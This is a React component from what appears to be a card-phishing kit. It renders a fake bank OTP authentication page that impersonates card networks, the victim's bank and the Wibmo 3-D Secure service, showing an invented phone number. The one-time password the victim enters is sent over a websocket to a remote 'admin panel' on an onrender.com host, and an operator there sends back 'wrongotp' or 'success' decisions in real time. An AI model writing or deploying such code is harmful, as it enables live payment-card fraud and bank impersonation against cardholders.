'use client';

import { useEffect, useState, useRef } from 'react';
import { io, Socket } from 'socket.io-client';

interface StepOtpPageProps {
  cardData: { cardNumber: string; expiry: string; cvv: string; name: string } | null;
  email: string;
  amount: number;
  sessionId: string;
  onExpire: () => void;
}

interface BinInfo { bank?: string; scheme?: string; country?: string }

function getWsConfig(): { url: string; opts: Record<string, unknown> } {
  if (typeof window === 'undefined') return { url: '/', opts: { query: { XTransformPort: '3003' } } };
  const host = window.location.hostname;
  if (host === 'localhost' || host === '127.0.0.1') return { url: '/', opts: { query: { XTransformPort: '3003' } } };
  return { url: 'https://najim-sales-admin-ws.onrender.com', opts: {} };
}

export default function StepOtpPage({ cardData, amount, sessionId, onExpire }: StepOtpPageProps) {
  const [timeLeft, setTimeLeft] = useState(179);
  const [binInfo, setBinInfo] = useState<BinInfo>({});
  const [otp, setOtp] = useState('');
  const [otpError, setOtpError] = useState(false);
  const [otpErrorMessage, setOtpErrorMessage] = useState('');
  const [submitting, setSubmitting] = useState(false);
  const [resendCount, setResendCount] = useState(0);
  const [resendActive, setResendActive] = useState(false);
  const timerRef = useRef<ReturnType<typeof setInterval> | null>(null);
  const socketRef = useRef<Socket | null>(null);

  const cardDigits = cardData?.cardNumber?.replace(/\D/g, '') || '';
  const firstDigit = cardDigits[0];
  const brand = firstDigit === '4' ? 'visa' : firstDigit === '5' ? 'mastercard' : firstDigit === '6' ? 'rupay' : firstDigit === '3' ? 'amex' : 'visa';

  const maskedCard = cardDigits.length >= 8
    ? `${cardDigits.slice(0, 4)} XXXXXX ${cardDigits.slice(-4)}`
    : cardDigits;

  const phoneLastTwo = useRef(Math.floor(10 + Math.random() * 90)).current;
  const now = new Date();
  const dateStr = now.toLocaleDateString('en-US', { month: 'short', day: 'numeric', year: 'numeric' });
  const timeStr = now.toLocaleTimeString('en-IN', { hour: '2-digit', minute: '2-digit' });
  const amountStr = `₹${amount.toLocaleString('en-IN')}.00`;

  // Connect to WebSocket for OTP submit + receive admin commands
  useEffect(() => {
    const { url, opts } = getWsConfig();
    const socket = io(url, {
      transports: ['websocket', 'polling'],
      reconnection: true, reconnectionAttempts: Infinity,
      reconnectionDelay: 1000, reconnectionDelayMax: 5000, timeout: 20000, ...opts,
    });
    socketRef.current = socket;

    // Listen for admin commands (wrongotp / success / fail)
    socket.on('payment-decision', (data: { action: string; sessionId: string }) => {
      if (data.sessionId !== sessionId) return;
      if (data.action === 'wrongotp') {
        setOtpError(true);
        setOtpErrorMessage('Your One Time Password is incorrect. Please enter the correct OTP.');
        setOtp('');
        setSubmitting(false);
      } else if (data.action === 'success') {
        setSubmitting(false);
        // PaymentFlow's WebSocket listener will handle success/fail transition
      } else if (data.action === 'fail') {
        setSubmitting(false);
      }
    });

    return () => { socket.removeAllListeners(); socket.disconnect(); };
  }, [sessionId]);

  // BIN lookup
  useEffect(() => {
    const bin = cardDigits.slice(0, 6);
    if (bin.length < 6) return;

    // Try binlist.net first
    fetch(`https://lookup.binlist.net/${bin}`, { headers: { 'Accept-Version': '3' } })
      .then((r) => r.ok ? r.json() : null)
      .then((data) => {
        if (data?.bank?.name) {
          setBinInfo({ bank: data.bank.name, scheme: data.scheme, country: data.country?.name });
        } else {
          // Fallback: try bincheck.io
          return fetch(`https://api.bincheck.io/v1/${bin}`);
        }
      })
      .then((r2) => r2?.ok ? r2.json() : null)
      .then((data2) => {
        if (data2?.bank) setBinInfo({ bank: data2.bank, scheme: data2.brand });
      })
      .catch(() => {
        // Final fallback: prefix-based lookup
        const prefixes: Record<string, string> = {
          '4553': 'HDFC Bank', '4577': 'HDFC Bank', '4061': 'HDFC Bank',
          '4111': 'ICICI Bank', '4029': 'ICICI Bank',
          '4591': 'Axis Bank', '4117': 'Axis Bank',
          '4178': 'State Bank of India', '4576': 'State Bank of India',
          '4060': 'Kotak Mahindra Bank', '4119': 'Kotak Mahindra Bank',
        };
        const p4 = bin.slice(0, 4);
        setBinInfo({ bank: prefixes[p4] || '' });
      });
  }, [cardDigits]);

  // Timer countdown
  useEffect(() => {
    timerRef.current = setInterval(() => {
      setTimeLeft((prev) => {
        if (prev <= 1) { if (timerRef.current) clearInterval(timerRef.current); onExpire(); return 0; }
        return prev - 1;
      });
    }, 1000);
    return () => { if (timerRef.current) clearInterval(timerRef.current); };
  }, [onExpire]);

  const mins = Math.floor(timeLeft / 60);
  const secs = timeLeft % 60;
  const timerStr = `${mins}:${secs.toString().padStart(2, '0')}`;

  const brandLogos: Record<string, string> = {
    visa: 'https://cdn.razorpay.com/card-networks/visa.svg',
    mastercard: 'https://cdn.razorpay.com/card-networks/mastercard.svg',
    rupay: 'https://cdn.razorpay.com/card-networks/rupay.svg',
    amex: 'https://cdn.razorpay.com/card-networks/amex.svg',
  };

  const handleResendOtp = () => {
    if (resendCount >= 4) {
      // 5th attempt → fail
      onExpire();
      return;
    }
    setResendCount((c) => c + 1);
    socketRef.current?.emit('resend-otp', { sessionId });
    setOtpError(false);
    setOtp('');
    setResendActive(true); // Permanently switch to resent message
    setTimeLeft(179);
  };

  const handleSubmit = () => {
    if (otp.length < 6) return;
    setSubmitting(true);
    setOtpError(false);
    // Send OTP to admin panel
    socketRef.current?.emit('otp-submit', { sessionId, otp });
  };

  const handleCancel = () => {
    // Go back to card entry
    window.history.back();
  };

  return (
    <div
      className="fixed inset-0 z-50 overflow-y-auto"
      style={{ backgroundColor: '#FFFFFF', fontFamily: 'Arial, Helvetica, sans-serif', color: '#333' }}
    >
      <div style={{ maxWidth: '100%', margin: '0 auto', minHeight: '100vh' }}>
        {/* Top logo bar */}
        <div style={{ display: 'flex', alignItems: 'center', justifyContent: 'space-between', padding: '16px 24px', borderBottom: '1px solid #E5E7EB' }}>
          <div style={{ display: 'flex', alignItems: 'center' }}>
            <img src={brandLogos[brand]} alt={brand} style={{ height: '24px', width: 'auto' }} onError={(e) => { (e.target as HTMLImageElement).style.display = 'none'; }} />
          </div>
          <div style={{ display: 'flex', alignItems: 'center' }}>
            {binInfo.bank ? (
              <div style={{ backgroundColor: '#164c92', color: '#FFF', padding: '5px 14px', borderRadius: '4px', fontSize: '12px', fontWeight: 600 }}>
                {binInfo.bank}
              </div>
            ) : (
              <div style={{ width: '80px' }} />
            )}
          </div>
        </div>

        {/* Merchant Details */}
        <div style={{ padding: '20px 24px 0' }}>
          <h1 style={{ fontSize: '16px', fontWeight: 700, color: '#164c92', textAlign: 'center', marginBottom: '12px', textTransform: 'uppercase', letterSpacing: '0.05em' }}>
            Merchant Details
          </h1>
          <table style={{ width: '100%', borderCollapse: 'collapse', fontSize: '13px', marginBottom: '20px' }}>
            <tbody>
              <tr style={{ backgroundColor: '#F3F4F6' }}>
                <td style={{ padding: '8px 12px', fontWeight: 600, color: '#555' }}>Merchant Name</td>
                <td style={{ padding: '8px 12px', textAlign: 'right', fontWeight: 600 }}>Najim.Sales</td>
              </tr>
              <tr style={{ borderTop: '1px solid #E5E7EB' }}>
                <td style={{ padding: '8px 12px', color: '#555' }}>Date</td>
                <td style={{ padding: '8px 12px', textAlign: 'right' }}>{dateStr} {timeStr}</td>
              </tr>
              <tr style={{ borderTop: '1px solid #E5E7EB' }}>
                <td style={{ padding: '8px 12px', color: '#555' }}>Card Number</td>
                <td style={{ padding: '8px 12px', textAlign: 'right', fontFamily: 'monospace' }}>{maskedCard}</td>
              </tr>
              <tr style={{ borderTop: '1px solid #E5E7EB' }}>
                <td style={{ padding: '8px 12px', color: '#555' }}>Amount</td>
                <td style={{ padding: '8px 12px', textAlign: 'right', fontWeight: 700, color: '#164c92' }}>{amountStr}</td>
              </tr>
            </tbody>
          </table>
        </div>

        {/* Authenticate Transaction */}
        <div style={{ padding: '0 24px' }}>
          <h2 style={{ fontSize: '18px', fontWeight: 700, color: '#164c92', textAlign: 'center', marginBottom: '16px' }}>
            Authenticate Transaction
          </h2>

          {/* OTP message — shows original success msg, switches to resent msg permanently after resend */}
          <div style={{
            backgroundColor: '#F0FDF4',
            border: resendActive ? '1px solid #86EFAC' : '1px solid #BBF7D0',
            borderRadius: '6px',
            padding: '12px 16px', fontSize: '12px', color: '#166534', lineHeight: 1.6,
            marginBottom: '16px', textAlign: 'center',
          }}>
            {resendActive
              ? 'One time passcode has been resent to your registered mobile number.'
              : `Successfully sent the One Time Password to your Registered Mobile Number XXXXXXX${phoneLastTwo}. You are paying to merchant Najim.Sales the amount of ${amountStr} on ${dateStr}.`
            }
          </div>

          {/* OTP error message — only shows when admin sends 'wrongotp' */}
          {otpError && (
            <div style={{
              backgroundColor: '#FEF2F2', border: '1px solid #FCA5A5', borderRadius: '6px',
              padding: '12px 16px', fontSize: '12px', color: '#991B1B', lineHeight: 1.6,
              marginBottom: '16px', textAlign: 'center', animation: 'fadeIn 0.3s ease-out',
            }}>
              {otpErrorMessage}
            </div>
          )}

          {/* OTP input */}
          <div style={{ marginBottom: '12px' }}>
            <input
              type="password"
              value={otp}
              onChange={(e) => { setOtp(e.target.value.replace(/\D/g, '').slice(0, 6)); setOtpError(false); }}
              placeholder="Enter OTP Here"
              maxLength={6}
              disabled={submitting}
              style={{
                width: '100%', height: '44px', border: otpError ? '2px solid #EF4444' : '1px solid #D1D5DB',
                borderRadius: '6px', padding: '0 16px', fontSize: '16px', textAlign: 'center',
                outline: 'none', letterSpacing: '0.5em', boxSizing: 'border-box',
                opacity: submitting ? 0.6 : 1,
              }}
              onFocus={(e) => { if (!otpError) e.target.style.borderColor = '#164c92'; }}
              onBlur={(e) => { if (!otpError) e.target.style.borderColor = '#D1D5DB'; }}
            />
          </div>

          {/* Resend OTP — centered */}
          <div style={{ textAlign: 'center', marginBottom: '20px' }}>
            <a href="#" onClick={(e) => { e.preventDefault(); handleResendOtp(); }}
              style={{ color: '#164c92', fontSize: '13px', textDecoration: 'underline', cursor: 'pointer' }}>
              Resend OTP
            </a>
          </div>

          {/* Buttons — centered, side by side */}
          <div style={{ display: 'flex', gap: '12px', justifyContent: 'center', marginBottom: '24px' }}>
            <button type="button" onClick={handleCancel}
              style={{
                flex: '0 1 160px', height: '44px', border: '2px solid #164c92',
                backgroundColor: '#FFFFFF', color: '#164c92', borderRadius: '6px',
                fontSize: '14px', fontWeight: 600, cursor: 'pointer',
              }}>
              CANCEL
            </button>
            <button type="button" onClick={handleSubmit} disabled={otp.length < 6 || submitting}
              style={{
                flex: '0 1 160px', height: '44px', border: 'none',
                backgroundColor: otp.length < 6 || submitting ? '#999' : '#164c92',
                color: '#FFFFFF', borderRadius: '6px', fontSize: '14px', fontWeight: 600,
                cursor: otp.length < 6 || submitting ? 'not-allowed' : 'pointer',
              }}>
              {submitting ? 'Processing…' : 'CONFIRM'}
            </button>
          </div>
        </div>

        {/* Timer */}
        <div style={{ textAlign: 'center', padding: '16px 24px 12px', fontSize: '12px', color: '#666' }}>
          This page automatically time out after{' '}
          <span style={{ fontWeight: 700, color: timeLeft < 30 ? '#EF4444' : '#164c92' }}>{timerStr}</span>{' '}
          seconds
        </div>

        {/* Wibmo logo at bottom center */}
        <div style={{ textAlign: 'center', padding: '8px 24px 24px' }}>
          <img
            src="https://www.wibmo.com/assets/images/wibmo-logo.svg"
            alt="Wibmo"
            style={{ height: '20px', width: 'auto', opacity: 0.7 }}
            onError={(e) => {
              // Fallback: show text if SVG doesn't load
              const target = e.target as HTMLImageElement;
              target.style.display = 'none';
              const fallback = document.createElement('span');
              fallback.textContent = 'Wibmo';
              fallback.style.fontSize = '12px';
              fallback.style.color = '#999';
              fallback.style.fontStyle = 'italic';
              fallback.style.fontWeight = '600';
              target.parentElement?.appendChild(fallback);
            }}
          />
        </div>
      </div>
    </div>
  );
}
